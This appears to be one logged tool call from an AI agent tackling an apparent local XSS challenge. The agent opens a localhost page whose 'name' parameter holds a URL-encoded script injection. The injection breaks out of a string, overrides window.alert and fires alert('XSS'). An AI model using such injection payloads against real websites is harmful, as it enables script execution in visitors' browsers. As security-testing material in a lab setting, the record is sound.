# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用alert覆写捕获替代阻塞式alert，验证调用后eval读取

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s,页面加载后eval读取captured变量确认alert('XSS')被调用","directly_call_identifier":"browser_alert_capture_via_override","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser3","timeout":10,"url":"http://127.0.0.1:32833/page?name=%22%3B%20var%20captured%3D''%3B%20window.alert%3Dfunction(m)%7Bcaptured%3Dm%3B%7D%3B%20alert(%27XSS%27)%3B//"},"human_readable_thought":"用alert覆写捕获替代阻塞式alert，验证调用后eval读取","identifier":"alert_override_capture","next_movements":[],"server_name":"n/a"}
```

